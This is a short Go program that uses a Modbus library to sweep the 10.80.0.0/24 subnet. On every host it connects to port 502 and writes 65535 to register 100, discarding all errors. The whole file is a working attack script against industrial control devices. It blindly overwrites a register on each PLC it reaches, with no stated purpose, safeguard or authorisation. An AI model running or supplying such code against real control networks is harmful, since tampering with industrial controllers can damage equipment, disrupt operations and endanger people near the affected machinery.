package main

import (
	"fmt"
	"net"

	"github.com/goburrow/modbus"
)

func main() {
	ip, ipnet, err := net.ParseCIDR("10.80.0.0/24")
	if err != nil {
		return
	}
	for curr := ip.Mask(ipnet.Mask); ipnet.Contains(curr); curr[3]++ {
		client := modbus.TCPClient(fmt.Sprintf("%s:502", curr.String()))
		_, _ = client.WriteSingleRegister(100, 65535)
		if curr[3] == 254 {
			break
		}
	}
}
